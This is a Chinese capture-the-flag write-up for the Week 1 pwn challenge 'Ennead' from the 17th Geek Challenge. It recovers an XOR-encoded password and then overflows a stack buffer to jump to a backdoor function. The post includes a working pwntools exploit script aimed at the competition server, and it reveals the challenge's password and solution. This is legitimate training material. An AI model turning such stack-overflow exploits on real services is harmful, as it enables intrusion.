---
title: "Ennead｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week1，Ennead 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week1"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 4
challenge: "Ennead"
discipline: "Pwn"
week: "Week1"
ShowToc: true
ShowPostNavLinks: true
---

先看保护（假装不知道这是什么题）

![Ennead 解题截图 1](74bfc79e126d380bf7a17b9323c7247f.png)

嗯~没开cancary，没开PIE，NX大概率是给ret2shellcode肘飞了，因为week1很难涉及mprotect，看看伪代码：

只有这里是重要的，前面就是有个9选项可以触发隐藏CG，然后需要输入一串由异或加密来的神秘密码，然后来到下图这个可以栈溢出的漏洞函数就行了，密码是密文和0x37异或回来的：M4int3n4nc3-S3cr3t

![Ennead 解题截图 2](b3546f114044c4a383e0562f890843ac.png)

就这了，一个简单的栈溢出改返回地址，练练代码水平，我不硬编码密码。

exp:

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
e = ELF('./chall')
io = remote('nc1.ctfplus.cn', 43301)

enc = e.read(e.sym['enc_pass'], 18)
password = bytes(c ^ 0x37 for c in enc)

io.sendlineafter(b'> ', b'9')
io.sendlineafter(b'password> ', password)

payload = flat(
    b'A' * 0x48,
    e.sym['backdoor'],
)
io.sendlineafter(b'code> ', payload)
io.interactive()
```
